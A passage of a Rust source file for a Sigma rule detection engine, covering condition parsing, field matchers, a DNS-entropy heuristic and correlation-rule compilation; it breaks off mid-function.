//! Live Community Sigma YAML Detection Engine (Pure Rust v5.0).
//!
//! Embeds the 20 core tracebox Sigma rules (`tracebox_core_sigma.yml`) via `include_str!`
//! and parses multi-document YAML with `serde_yaml_ng::Deserializer::from_str`.
//! Compiles field matchers (`|contains`, `|contains|all`, `|startswith`, `|endswith`, `|re`,
//! `|all`, `|cased`, wildcards `*`/`?`) and safe recursive-descent boolean condition ASTs
//! (`and`, `or`, `not`, parentheses, `1 of <pattern>`, `all of <pattern>`, `1 of them`,
//! `all of them`, `selection and not filter*`) with zero `eval`.

use std::collections::{HashMap, HashSet, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use regex::{Regex, RegexBuilder};
use serde::Deserialize;
use serde_json::{Map, Value as JsonValue};
use serde_yaml_ng::{Deserializer as YamlDeserializer, Value as YamlValue};
use sha2::{Digest, Sha256};

use crate::engine::types::{utc_now_iso, SigmaHit, SigmaRuleSummary, SigmaStatus};

/// Embedded 20 core tracebox Sigma rules (always armed standalone).
pub const DEFAULT_SIGMA_RULES: &str = include_str!("../../../rules/sigma/tracebox_core_sigma.yml");
/// Embedded 4 Hayabusa-compatible Sigma v2 temporal/count correlation rules.
pub const DEFAULT_SIGMA_CORRELATION_RULES: &str =
    include_str!("../../../rules/sigma/tracebox_sigma_v2_correlations.yml");

const MAX_SEEN_HITS: usize = 50_000;
const MAX_RECENT_HITS: usize = 100;
const MAX_SIGMA_YAML_BYTES: usize = 262_144;
const MAX_CORR_BUCKETS: usize = 2048;
const MAX_BUCKET_EVENTS: usize = 128;

fn level_to_severity(level: &str) -> &'static str {
    match level {
        "critical" => "CRITICAL",
        "high" => "HIGH",
        "medium" => "MEDIUM",
        "low" => "LOW",
        "informational" | "info" => "INFO",
        _ => "MEDIUM",
    }
}

fn extract_basename(path: &str) -> String {
    let clean = path.trim();
    if clean.is_empty() {
        return String::new();
    }
    clean
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(clean)
        .to_string()
}

fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn dns_high_entropy(query_name: &str) -> bool {
    let clean = query_name.trim().to_ascii_lowercase();
    let clean = clean.trim_end_matches('.');
    let labels: Vec<&str> = clean.split('.').filter(|l| !l.is_empty()).collect();
    if labels.is_empty() {
        return false;
    }
    let candidates = if labels.len() >= 3 {
        &labels[..labels.len() - 2]
    } else {
        &labels[..1]
    };
    let best = candidates
        .iter()
        .copied()
        .max_by(|a, b| {
            shannon_entropy(a)
                .partial_cmp(&shannon_entropy(b))
                .unwrap_or(std::cmp::Ordering::Equal)
                .then_with(|| a.len().cmp(&b.len()))
        })
        .unwrap_or("");
    best.len() >= 12 && shannon_entropy(best) >= 3.8
}

/// Allocation-free wildcard glob match (`*` = any sequence, `?` = any single char).
fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_idx: Option<usize> = None;
    let mut match_idx: usize = 0;

    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_idx = Some(pi);
            match_idx = ti;
            pi += 1;
        } else if let Some(si) = star_idx {
            pi = si + 1;
            match_idx += 1;
            ti = match_idx;
        } else {
            return false;
        }
    }

    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

fn sha256_hex(input: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(input.as_bytes());
    hex::encode(hasher.finalize())
}

// ============================================================================
// Safe Recursive-Descent Sigma Condition Parser & AST Evaluator
// ============================================================================

#[derive(Debug, Clone)]
enum CondNode {
    Ident(String),
    Quant { all: bool, pattern: String },
    Not(Box<CondNode>),
    And(Box<CondNode>, Box<CondNode>),
    Or(Box<CondNode>, Box<CondNode>),
}

impl CondNode {
    fn eval(&self, results: &HashMap<String, bool>) -> bool {
        match self {
            CondNode::Ident(name) => {
                if name.contains('*') || name.contains('?') {
                    let pat_l = name.to_ascii_lowercase();
                    results
                        .iter()
                        .filter(|(k, _)| glob_match(&pat_l, &k.to_ascii_lowercase()))
                        .any(|(_, &v)| v)
                } else {
                    results.get(name).copied().unwrap_or(false)
                }
            }
            CondNode::Quant { all, pattern } => {
                let pat_l = pattern.to_ascii_lowercase();
                let mut matched_vals: Vec<bool> = if pat_l == "them" {
                    let non_filters: Vec<bool> = results
                        .iter()
                        .filter(|(k, _)| !k.to_ascii_lowercase().starts_with("filter"))
                        .map(|(_, &v)| v)
                        .collect();
                    if non_filters.is_empty() {
                        results.values().copied().collect()
                    } else {
                        non_filters
                    }
                } else {
                    results
                        .iter()
                        .filter(|(k, _)| glob_match(&pat_l, &k.to_ascii_lowercase()))
                        .map(|(_, &v)| v)
                        .collect()
                };

                if matched_vals.is_empty() {
                    return false;
                }
                if *all {
                    matched_vals.drain(..).all(|v| v)
                } else {
                    matched_vals.drain(..).any(|v| v)
                }
            }
            CondNode::Not(child) => !child.eval(results),
            CondNode::And(lhs, rhs) => lhs.eval(results) && rhs.eval(results),
            CondNode::Or(lhs, rhs) => lhs.eval(results) || rhs.eval(results),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    LParen,
    RParen,
    And,
    Or,
    Not,
    Quant { all: bool, pattern: String },
    Ident(String),
}

fn tokenize_condition(expr: &str) -> Result<Vec<Token>, String> {
    let trimmed = expr.trim();
    if trimmed.is_empty() {
        return Err("Sigma detection.condition is empty".to_string());
    }

    let chars: Vec<char> = trimmed.chars().collect();
    let mut raw_words: Vec<String> = Vec::new();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if ch.is_whitespace() {
            i += 1;
            continue;
        }
        if ch == '(' {
            raw_words.push("(".to_string());
            i += 1;
            continue;
        }
        if ch == ')' {
            raw_words.push(")".to_string());
            i += 1;
            continue;
        }
        if ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-' | '*' | '?') {
            let start = i;
            while i < chars.len()
                && (chars[i].is_ascii_alphanumeric()
                    || matches!(chars[i], '_' | '-' | '*' | '?'))
            {
                i += 1;
            }
            raw_words.push(chars[start..i].iter().collect());
            continue;
        }
        return Err(format!(
            "Invalid Sigma condition syntax near '{}'",
            chars[i..chars.len().min(i + 20)].iter().collect::<String>()
        ));
    }

    if raw_words.is_empty() {
        return Err("Sigma detection.condition contains no tokens".to_string());
    }

    let mut tokens = Vec::with_capacity(raw_words.len());
    let mut idx = 0usize;
    while idx < raw_words.len() {
        let w = &raw_words[idx];
        let wl = w.to_ascii_lowercase();
        if w == "(" {
            tokens.push(Token::LParen);
            idx += 1;
        } else if w == ")" {
            tokens.push(Token::RParen);
            idx += 1;
        } else if (wl == "1" || wl == "all")
            && idx + 2 < raw_words.len()
            && raw_words[idx + 1].eq_ignore_ascii_case("of")
        {
            let pat = raw_words[idx + 2].clone();
            if pat == "(" || pat == ")" {
                return Err(format!("Invalid quantifier target '{pat}' in '{expr}'"));
            }
            tokens.push(Token::Quant {
                all: wl == "all",
                pattern: pat,
            });
            idx += 3;
        } else if wl == "and" {
            tokens.push(Token::And);
            idx += 1;
        } else if wl == "or" {
            tokens.push(Token::Or);
            idx += 1;
        } else if wl == "not" {
            tokens.push(Token::Not);
            idx += 1;
        } else {
            tokens.push(Token::Ident(w.clone()));
            idx += 1;
        }
    }

    Ok(tokens)
}

struct ConditionParser<'a> {
    expr: &'a str,
    tokens: Vec<Token>,
    pos: usize,
    known: &'a HashSet<String>,
}

impl<'a> ConditionParser<'a> {
    fn parse(expr: &'a str, known: &'a HashSet<String>) -> Result<CondNode, String> {
        let tokens = tokenize_condition(expr)?;
        let mut parser = Self {
            expr,
            tokens,
            pos: 0,
            known,
        };
        let node = parser.parse_or()?;
        if let Some(tok) = parser.peek() {
            return Err(format!(
                "Unexpected trailing token {:?} in Sigma condition '{}'",
                tok, parser.expr
            ));
        }
        Ok(node)
    }

    fn peek(&self) -> Option<&Token> {
        self.tokens.get(self.pos)
    }

    fn next(&mut self) -> Option<Token> {
        if self.pos < self.tokens.len() {
            let tok = self.tokens[self.pos].clone();
            self.pos += 1;
            Some(tok)
        } else {
            None
        }
    }

    fn parse_or(&mut self) -> Result<CondNode, String> {
        let mut left = self.parse_and()?;
        while matches!(self.peek(), Some(Token::Or)) {
            self.next();
            let right = self.parse_and()?;
            left = CondNode::Or(Box::new(left), Box::new(right));
        }
        Ok(left)
    }

    fn parse_and(&mut self) -> Result<CondNode, String> {
        let mut left = self.parse_not()?;
        while matches!(self.peek(), Some(Token::And)) {
            self.next();
            let right = self.parse_not()?;
            left = CondNode::And(Box::new(left), Box::new(right));
        }
        Ok(left)
    }

    fn parse_not(&mut self) -> Result<CondNode, String> {
        if matches!(self.peek(), Some(Token::Not)) {
            self.next();
            let child = self.parse_not()?;
            return Ok(CondNode::Not(Box::new(child)));
        }
        self.parse_primary()
    }

    fn parse_primary(&mut self) -> Result<CondNode, String> {
        let tok = self
            .next()
            .ok_or_else(|| format!("Unexpected end of Sigma condition '{}'", self.expr))?;
        match tok {
            Token::LParen => {
                let node = self.parse_or()?;
                match self.next() {
                    Some(Token::RParen) => Ok(node),
                    other => Err(format!(
                        "Expected ')' in Sigma condition '{}', got {:?}",
                        self.expr, other
                    )),
                }
            }
            Token::Quant { all, pattern } => Ok(CondNode::Quant { all, pattern }),
            Token::Ident(ident) => {
                if !ident.contains('*') && !ident.contains('?') && !self.known.contains(&ident) {
                    return Err(format!(
                        "Unknown selection identifier '{}' in Sigma condition '{}'",
                        ident, self.expr
                    ));
                }
                Ok(CondNode::Ident(ident))
            }
            other => Err(format!(
                "Unexpected token {:?} in Sigma condition '{}'",
                other, self.expr
            )),
        }
    }
}

// ============================================================================
// Compiled Field Matchers & Sigma Rule Structures
// ============================================================================

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum MatchOp {
    Exact,
    Contains,
    StartsWith,
    EndsWith,
    Regex,
}

#[derive(Debug, Clone)]
enum CompiledPattern {
    Null,
    Text(String),
    Regex(Regex),
}

#[derive(Debug, Clone)]
struct CompiledFieldMatcher {
    field_lower: String,
    op: MatchOp,
    require_all: bool,
    cased: bool,
    patterns: Vec<CompiledPattern>,
}

impl CompiledFieldMatcher {
    fn eval(&self, norm_event: &HashMap<String, String>) -> bool {
        let Some(val) = norm_event.get(&self.field_lower) else {
            return if self.require_all {
                self.patterns
                    .iter()
                    .all(|p| matches!(p, CompiledPattern::Null))
            } else {
                self.patterns
                    .iter()
                    .any(|p| matches!(p, CompiledPattern::Null))
            };
        };

        let check = |pat: &CompiledPattern| -> bool {
            match pat {
                CompiledPattern::Null => val.is_empty(),
                CompiledPattern::Regex(re) => re.is_match(val),
                CompiledPattern::Text(p) => {
                    let cand_owned;
                    let cand: &str = if self.cased {
                        val.as_str()
                    } else {
                        cand_owned = val.to_ascii_lowercase();
                        cand_owned.as_str()
                    };
                    match self.op {
                        MatchOp::Contains => cand.contains(p.as_str()),
                        MatchOp::StartsWith => cand.starts_with(p.as_str()),
                        MatchOp::EndsWith => cand.ends_with(p.as_str()),
                        MatchOp::Exact => {
                            if p.contains('*') || p.contains('?') {
                                glob_match(p.as_str(), cand)
                            } else {
                                cand == p.as_str()
                            }
                        }
                        MatchOp::Regex => false,
                    }
                }
            }
        };

        if self.require_all {
            self.patterns.iter().all(check)
        } else {
            self.patterns.iter().any(check)
        }
    }
}

#[derive(Debug, Clone)]
enum CompiledSelection {
    FieldMap(Vec<CompiledFieldMatcher>),
    ListOfMaps(Vec<Vec<CompiledFieldMatcher>>),
    Keywords(Vec<String>),
}

impl CompiledSelection {
    fn eval(&self, norm_event: &HashMap<String, String>, full_text_lower: &str) -> bool {
        match self {
            CompiledSelection::FieldMap(matchers) => matchers.iter().all(|m| m.eval(norm_event)),
            CompiledSelection::ListOfMaps(groups) => groups
                .iter()
                .any(|grp| grp.iter().all(|m| m.eval(norm_event))),
            CompiledSelection::Keywords(kws) => {
                kws.iter().any(|kw| full_text_lower.contains(kw.as_str()))
            }
        }
    }
}

fn yaml_scalar_to_string(v: &YamlValue) -> Option<String> {
    match v {
        YamlValue::Null => None,
        YamlValue::Bool(b) => Some(if *b { "true" } else { "false" }.to_string()),
        YamlValue::Number(n) => Some(n.to_string()),
        YamlValue::String(s) => Some(s.clone()),
        YamlValue::Tagged(t) => yaml_scalar_to_string(&t.value),
        _ => None,
    }
}

fn compile_field_spec(raw_key: &str, raw_val: &YamlValue) -> Result<CompiledFieldMatcher, String> {
    let parts: Vec<&str> = raw_key
        .split('|')
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .collect();
    if parts.is_empty() {
        return Err(format!("Invalid empty Sigma field key: '{raw_key}'"));
    }

    let field_lower = parts[0].to_ascii_lowercase();
    let mut op = MatchOp::Exact;
    let mut require_all = false;
    let mut cased = false;

    for mod_raw in &parts[1..] {
        match mod_raw.to_ascii_lowercase().as_str() {
            "contains" => op = MatchOp::Contains,
            "startswith" => op = MatchOp::StartsWith,
            "endswith" => op = MatchOp::EndsWith,
            "re" => op = MatchOp::Regex,
            "all" => require_all = true,
            "cased" => cased = true,
            other => {
                return Err(format!(
                    "Unsupported Sigma field modifier '|{other}' in '{raw_key}'"
                ));
            }
        }
    }

    let items: Vec<&YamlValue> = match raw_val {
        YamlValue::Sequence(seq) => seq.iter().collect(),
        other => vec![other],
    };
    if items.is_empty() {
        return Err(format!(
            "Sigma field '{raw_key}' cannot have an empty pattern list"
        ));
    }

    let mut patterns = Vec::with_capacity(items.len());
    for item in items {
        if item.is_null() {
            patterns.push(CompiledPattern::Null);
            continue;
        }
        let s = yaml_scalar_to_string(item)
            .ok_or_else(|| format!("Non-scalar value in Sigma field '{raw_key}'"))?;
        if op == MatchOp::Regex {
            let re = RegexBuilder::new(&s)
                .case_insensitive(!cased)
                .build()
                .map_err(|e| format!("Invalid regex in Sigma field '{raw_key}': {e}"))?;
            patterns.push(CompiledPattern::Regex(re));
        } else {
            let stored = if cased { s } else { s.to_ascii_lowercase() };
            patterns.push(CompiledPattern::Text(stored));
        }
    }

    Ok(CompiledFieldMatcher {
        field_lower,
        op,
        require_all,
        cased,
        patterns,
    })
}

fn compile_mapping_matchers(
    map: &serde_yaml_ng::Mapping,
) -> Result<Vec<CompiledFieldMatcher>, String> {
    let mut matchers = Vec::with_capacity(map.len());
    for (k, v) in map {
        let key_str = yaml_scalar_to_string(k)
            .ok_or_else(|| "Sigma selection field key must be a string".to_string())?;
        matchers.push(compile_field_spec(&key_str, v)?);
    }
    Ok(matchers)
}

fn compile_selection_block(raw_block: &YamlValue) -> Result<CompiledSelection, String> {
    match raw_block {
        YamlValue::Mapping(map) => Ok(CompiledSelection::FieldMap(compile_mapping_matchers(map)?)),
        YamlValue::Sequence(seq) => {
            if !seq.is_empty() && seq.iter().all(|v| matches!(v, YamlValue::Mapping(_))) {
                let mut groups = Vec::with_capacity(seq.len());
                for item in seq {
                    if let YamlValue::Mapping(m) = item {
                        groups.push(compile_mapping_matchers(m)?);
                    }
                }
                Ok(CompiledSelection::ListOfMaps(groups))
            } else {
                let keywords: Vec<String> = seq
                    .iter()
                    .filter_map(yaml_scalar_to_string)
                    .map(|s| s.to_ascii_lowercase())
                    .collect();
                Ok(CompiledSelection::Keywords(keywords))
            }
        }
        _ => Err("Unsupported Sigma selection block type".to_string()),
    }
}

fn extract_mitre_tags(tags_val: Option<&YamlValue>) -> Vec<String> {
    let Some(YamlValue::Sequence(seq)) = tags_val else {
        return Vec::new();
    };
    let mut found: HashSet<String> = HashSet::new();
    for item in seq {
        if let Some(tag) = yaml_scalar_to_string(item) {
            let t = tag.trim().to_ascii_lowercase();
            if let Some(rest) = t.strip_prefix("attack.") {
                if is_mitre_technique_id(rest) {
                    found.insert(rest.to_ascii_uppercase());
                }
            }
        }
    }
    let mut sorted: Vec<String> = found.into_iter().collect();
    sorted.sort();
    sorted
}

fn is_mitre_technique_id(s: &str) -> bool {
    let bytes = s.as_bytes();
    if bytes.len() == 5 {
        bytes[0] == b't' && bytes[1..5].iter().all(|b| b.is_ascii_digit())
    } else if bytes.len() == 9 {
        bytes[0] == b't'
            && bytes[1..5].iter().all(|b| b.is_ascii_digit())
            && bytes[5] == b'.'
            && bytes[6..9].iter().all(|b| b.is_ascii_digit())
    } else {
        false
    }
}

fn yaml_to_json(v: &YamlValue) -> JsonValue {
    match v {
        YamlValue::Null => JsonValue::Null,
        YamlValue::Bool(b) => JsonValue::Bool(*b),
        YamlValue::Number(n) => {
            if let Some(i) = n.as_i64() {
                JsonValue::from(i)
            } else if let Some(u) = n.as_u64() {
                JsonValue::from(u)
            } else if let Some(f) = n.as_f64() {
                serde_json::Number::from_f64(f)
                    .map(JsonValue::Number)
                    .unwrap_or(JsonValue::Null)
            } else {
                JsonValue::String(n.to_string())
            }
        }
        YamlValue::String(s) => JsonValue::String(s.clone()),
        YamlValue::Sequence(seq) => JsonValue::Array(seq.iter().map(yaml_to_json).collect()),
        YamlValue::Mapping(map) => {
            let mut obj = Map::new();
            for (k, val) in map {
                if let Some(ks) = yaml_scalar_to_string(k) {
                    obj.insert(ks, yaml_to_json(val));
                }
            }
            JsonValue::Object(obj)
        }
        YamlValue::Tagged(t) => yaml_to_json(&t.value),
    }
}

#[derive(Debug, Clone)]
pub(crate) struct CompiledSigmaRule {
    pub(crate) id: String,
    pub(crate) title: String,
    level: String,
    description: String,
    logsource: HashMap<String, String>,
    logsource_json: JsonValue,
    mitre: Vec<String>,
    selections: HashMap<String, CompiledSelection>,
    condition_ast: CondNode,
    pub(crate) raw_yaml: YamlValue,
    enabled: bool,
    hits: u64,
    rule_status: String,
}

impl CompiledSigmaRule {
    pub(crate) fn eval_raw_event(&self, raw_event: &JsonValue, source_type: &str) -> bool {
        let Some(obj) = raw_event.as_object() else {
            return false;
        };
        let (norm_event, full_text) = normalize_event_fields(obj, source_type);
        if !logsource_matches(self, source_type, &norm_event) {
            return false;
        }
        let sel_results: HashMap<String, bool> = self
            .selections
            .iter()
            .map(|(sname, sel)| (sname.clone(), sel.eval(&norm_event, &full_text)))
            .collect();
        self.condition_ast.eval(&sel_results)
    }

    fn to_summary(&self) -> SigmaRuleSummary {
        SigmaRuleSummary {
            id: self.id.clone(),
            title: self.title.clone(),
            level: self.level.clone(),
            logsource: self.logsource_json.clone(),
            mitre: self.mitre.clone(),
            hits: self.hits,
            enabled: self.enabled,
            description: self.description.clone(),
            status: if self.enabled {
                self.rule_status.clone()
            } else {
                "disabled".to_string()
            },
            rule_type: "detection".to_string(),
            correlation_type: None,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum CorrelationKind {
    EventCount,
    Temporal,
    TemporalOrdered,
}

impl CorrelationKind {
    fn as_str(self) -> &'static str {
        match self {
            Self::EventCount => "event_count",
            Self::Temporal => "temporal",
            Self::TemporalOrdered => "temporal_ordered",
        }
    }
}

#[derive(Debug, Clone, Default)]
struct CorrelationCondition {
    gte: Option<u64>,
    gt: Option<u64>,
    lte: Option<u64>,
    lt: Option<u64>,
    eq: Option<u64>,
}

impl CorrelationCondition {
    fn matches_count(&self, count: u64) -> bool {
        if let Some(v) = self.gte {
            if count < v {
                return false;
            }
        }
        if let Some(v) = self.gt {
            if count <= v {
                return false;
            }
        }
        if let Some(v) = self.lte {
            if count > v {
                return false;
            }
        }
        if let Some(v) = self.lt {
            if count >= v {
                return false;
            }
        }
        if let Some(v) = self.eq {
            if count != v {
                return false;
            }
        }
        true
    }
}

#[derive(Debug, Clone)]
pub(crate) struct CompiledCorrelationRule {
    pub(crate) id: String,
    pub(crate) title: String,
    level: String,
    description: String,
    mitre: Vec<String>,
    kind: CorrelationKind,
    rules: Vec<String>,
    group_by: Vec<String>,
    timespan_secs: u64,
    condition: CorrelationCondition,
    generate: bool,
    pub(crate) raw_yaml: YamlValue,
    enabled: bool,
    hits: u64,
    rule_status: String,
}

impl CompiledCorrelationRule {
    fn to_summary(&self) -> SigmaRuleSummary {
        SigmaRuleSummary {
            id: self.id.clone(),
            title: self.title.clone(),
            level: self.level.clone(),
            logsource: serde_json::json!({
                "product": "windows",
                "category": "correlation",
                "correlation_type": self.kind.as_str(),
                "timespan_secs": self.timespan_secs,
                "rules": self.rules,
            }),
            mitre: self.mitre.clone(),
            hits: self.hits,
            enabled: self.enabled,
            description: self.description.clone(),
            status: if self.enabled {
                self.rule_status.clone()
            } else {
                "disabled".to_string()
            },
            rule_type: "correlation".to_string(),
            correlation_type: Some(self.kind.as_str().to_string()),
        }
    }
}

#[derive(Debug, Clone)]
enum CompiledRuleEntry {
    Detection(CompiledSigmaRule),
    Correlation(CompiledCorrelationRule),
}

impl CompiledRuleEntry {
    fn id(&self) -> &str {
        match self {
            Self::Detection(r) => &r.id,
            Self::Correlation(r) => &r.id,
        }
    }

    fn enabled(&self) -> bool {
        match self {
            Self::Detection(r) => r.enabled,
            Self::Correlation(r) => r.enabled,
        }
    }

    fn set_enabled(&mut self, val: bool) {
        match self {
            Self::Detection(r) => r.enabled = val,
            Self::Correlation(r) => r.enabled = val,
        }
    }

    fn hits(&self) -> u64 {
        match self {
            Self::Detection(r) => r.hits,
            Self::Correlation(r) => r.hits,
        }
    }

    fn set_hits(&mut self, hits: u64) {
        match self {
            Self::Detection(r) => r.hits = hits,
            Self::Correlation(r) => r.hits = hits,
        }
    }

    fn raw_yaml(&self) -> &YamlValue {
        match self {
            Self::Detection(r) => &r.raw_yaml,
            Self::Correlation(r) => &r.raw_yaml,
        }
    }

    fn to_summary(&self) -> SigmaRuleSummary {
        match self {
            Self::Detection(r) => r.to_summary(),
            Self::Correlation(r) => r.to_summary(),
        }
    }
}

fn parse_sigma_timespan_secs(raw: &str) -> Result<u64, String> {
    let trimmed = raw.trim().to_ascii_lowercase();
    if trimmed.is_empty() {
        return Err("Correlation timespan cannot be empty".to_string());
    }
    let (num_part, mult) = if let Some(s) = trimmed.strip_suffix("ms") {
        let ms = s
            .trim()
            .parse::<u64>()
            .map_err(|_| format!("Invalid correlation timespan '{raw}'"))?;
        if ms == 0 {
            return Err("Correlation timespan must be greater than 0".to_string());
        }
        return Ok((ms / 1000).max(1));
    } else if let Some(s) = trimmed.strip_suffix('s') {
        (s.trim(), 1u64)
    } else if let Some(s) = trimmed.strip_suffix('m') {
        (s.trim(), 60u64)
    } else if let Some(s) = trimmed.strip_suffix('h') {
        (s.trim(), 3600u64)
    } else if let Some(s) = trimmed.strip_suffix('d') {
        (s.trim(), 86_400u64)
    } else {
        (trimmed.as_str(), 1u64)
    };
    let n = num_part
        .parse::<u64>()
        .map_err(|_| format!("Invalid correlation timespan '{raw}'"))?;
    let total = n.saturating_mul(mult).min(i64::MAX as u64);
    if total == 0 {
        return Err("Correlation timespan must be greater than 0".to_string());
    }
    Ok(total)
}

fn parse_event_epoch_secs(obj: &Map<String, JsonValue>) -> i64 {
    let ts_raw = first_non_empty(obj, &["timestamp", "ts"]);
    if !ts_raw.is_empty() {
        if let Ok(dt) = chrono::DateTime::parse_from_rfc3339(&ts_raw) {
            return dt.timestamp();
        }
    }
    chrono::Utc::now().timestamp()
}

fn compile_correlation_doc(
    doc: &YamlValue,
    known_rule_ids: &HashSet<String>,
) -> Result<CompiledCorrelationRule, String> {
    let map = doc
        .as_mapping()
        .ok_or_else(|| "Sigma correlation document must be a YAML mapping".to_string())?;

    let get_str = |key: &str| -> String {
        map.get(YamlValue::String(key.to_string()))
            .and_then(yaml_scalar_to_string)
            .map(|s| s.trim().to_string())
            .unwrap_or_default()
    };

    let title = get_str("title");
    if title.is_empty() {
        return Err("Sigma correlation rule is missing required 'title' field".to_string());
    }

    let corr_val = map
        .get(YamlValue::String("correlation".to_string()))
        .and_then(|v| v.as_mapping())
        .ok_or_else(|| format!("Sigma rule '{title}' is missing 'correlation' mapping"))?;

    let kind_raw = corr_val
        .get(YamlValue::String("type".to_string()))
        .and_then(yaml_scalar_to_string)
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let kind = match kind_raw.as_str() {
        "event_count" => CorrelationKind::EventCount,
        "temporal" => CorrelationKind::Temporal,
        "temporal_ordered" => CorrelationKind::TemporalOrdered,
        other => {
            return Err(format!(
                "Unsupported correlation type '{other}' in '{title}' (expected event_count, temporal, or temporal_ordered)"
            ));
        }
    };

    let timespan_raw = corr_val
        .get(YamlValue::String("timespan".to_string()))
        .or_else(|| corr_val.get(YamlValue::String("timeframe".to_string())))
        .and_then(yaml_scalar_to_string)
        .ok_or_else(|| format!("Correlation rule '{title}' is missing required 'timespan'"))?;
    let timespan_secs = parse_sigma_timespan_secs(&timespan_raw)?;

    let rules_val = corr_val
        .get(YamlValue::String("rules".to_string()))
        .ok_or_else(|| format!("Correlation rule '{title}' is missing required 'rules' list"))?;
    let mut rules: Vec<String> = match rules_val {
        YamlValue::Sequence(seq) => {
            let mut list = Vec::with_capacity(seq.len());
            for item in seq {
                let s = match item {
                    YamlValue::String(s) => s.trim().to_string(),
                    _ => {
                        return Err(format!(
                            "Correlation rule '{title}' 'rules' entries must be rule ID strings"
                        ));
                    }
                };
                if s.is_empty() {
                    return Err(format!("Correlation rule '{title}' contains empty rule reference"));
                }
                list.push(s);
            }
            list
        }
        YamlValue::String(s) if !s.trim().is_empty() => vec![s.trim().to_string()],
        _ => {
            return Err(format!(
                "Correlation rule '{title}' 'rules' must be a non-empty list of rule IDs"
            ));
        }
    };
    if rules.is_empty() {
        return Err(format!("Correlation rule '{title}' must reference at least one rule"));
    }
    for ref_id in &rules {
        if !known_rule_ids.contains(ref_id) {
            return Err(format!(
                "Correlation rule '{title}' references unknown base rule '{ref_id}'"
            ));
        }
    }
    if matches!(kind, CorrelationKind::Temporal | CorrelationKind::TemporalOrdered) && rules.len() < 2 {
        return Err(format!(
            "Correlation rule '{title}' ({}) requires at least 2 referenced rules",
            kind.as_str()
        ));
    }

    let group_by: Vec<String> = match corr_val.get(YamlValue::String("group-by".to_string())) {
        None | Some(YamlValue::Null) => Vec::new(),
        Some(YamlValue::Sequence(seq)) => {
            let mut out = Vec::with_capacity(seq.len());
            for item in seq {
                let YamlValue::String(s) = item else {
                    return Err(format!(
                        "Correlation rule '{title}' 'group-by' must contain only field name strings"
                    ));
                };
                let trimmed = s.trim();
                if trimmed.is_empty() {
                    return Err(format!(
                        "Correlation rule '{title}' 'group-by' contains empty field name"
                    ));
                }
                out.push(trimmed.to_ascii_lowercase());
            }
            out
        }
        Some(YamlValue::String(s)) if !s.trim().is_empty() => {
            vec![s.trim().to_ascii_lowercase()]
        }
        _ => {
            return Err(format!(
                "Correlation rule '{title}' 'group-by' must be a string or list of field name strings"
            ));
        }
    };

    let mut condition = CorrelationCondition::default();
    let mut has_explicit_cond = false;
    if let Some(cond_raw) = corr_val.get(YamlValue::String("condition".to_string())) {
        let cond_map = cond_raw.as_mapping().ok_or_else(|| {
            format!("Correlation rule '{title}' 'condition' must be a mapping")
        })?;
        for (k, v) in cond_map {
            let Some(k_str) = yaml_scalar_to_string(k) else {
                return Err(format!("Invalid condition operator in correlation rule '{title}'"));
            };
            let op = k_str.trim().to_ascii_lowercase();
            let threshold = v.as_i64().ok_or_else(|| {
                format!("Correlation threshold '{op}' in '{title}' must be an integer")
            })?;
            if threshold <= 0 {
                return Err(format!(
                    "Correlation threshold '{op}' in '{title}' must be > 0 (got {threshold})"
                ));
            }
            let val_u = threshold as u64;
            has_explicit_cond = true;
            match op.as_str() {
                "gte" => condition.gte = Some(val_u),
                "gt" => condition.gt = Some(val_u),
                "lte" => condition.lte = Some(val_u),
                "lt" => condition.lt = Some(val_u),
                "eq" => condition.eq = Some(val_u),
                other => {
                    return Err(format!(
                        "Unsupported correlation condition operator '{other}' in '{title}'"
                    ));
                }
            }
        }
    }
    if kind == CorrelationKind::EventCount && !has_explicit_cond {
        return Err(format!(
            "event_count correlation rule '{title}' requires a 'condition' threshold (e.g. gte: 3)"
        ));
    }

    let generate = match corr_val.get(YamlValue::String("generate".to_string())) {
        None | Some(YamlValue::Null) => true,
        Some(YamlValue::Bool(b)) => *b,
        Some(other) => {
            return Err(format!(
                "Correlation rule '{title}' 'generate' must be boolean, got {other:?}"
            ));
        }
    };

    let mut rule_id = get_str("id");
    if rule_id.is_empty() {
        let slug: String = title
            .to_ascii_lowercase()
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
            .collect();
        let slug = slug.trim_matches('-');
        let slug = if slug.is_empty() {
            "corr"
        } else if slug.len() > 24 {
            &slug[..24]
        } else {
            slug
        };
        let short_hash = &sha256_hex(&format!("{title}|{}|{}", kind.as_str(), rules.join(",")))[..8];
        rule_id = format!("corr-{slug}-{short_hash}");
    }

    let level_raw = get_str("level").to_ascii_lowercase();
    let level = match level_raw.as_str() {
        "critical" | "high" | "medium" | "low" | "informational" | "info" => level_raw,
        _ => "high".to_string(),
    };
    let rule_status = {
        let st = get_str("status");
        if st.is_empty() {
            "stable".to_string()
        } else {
            st
        }
    };
    let mitre = extract_mitre_tags(map.get(YamlValue::String("tags".to_string())));

    // Preserve rule order as written in YAML
    let _ = &mut rules;

    Ok(CompiledCorrelationRule {
        id: rule_id,
        title,
        level,
        description: get_str("description"),
        mitre,
        kind,
        rules,
        group_by,
        timespan_secs,
        condition,
        generate,
        raw_yaml: doc.clone(),
        enabled: true,
        hits: 0,
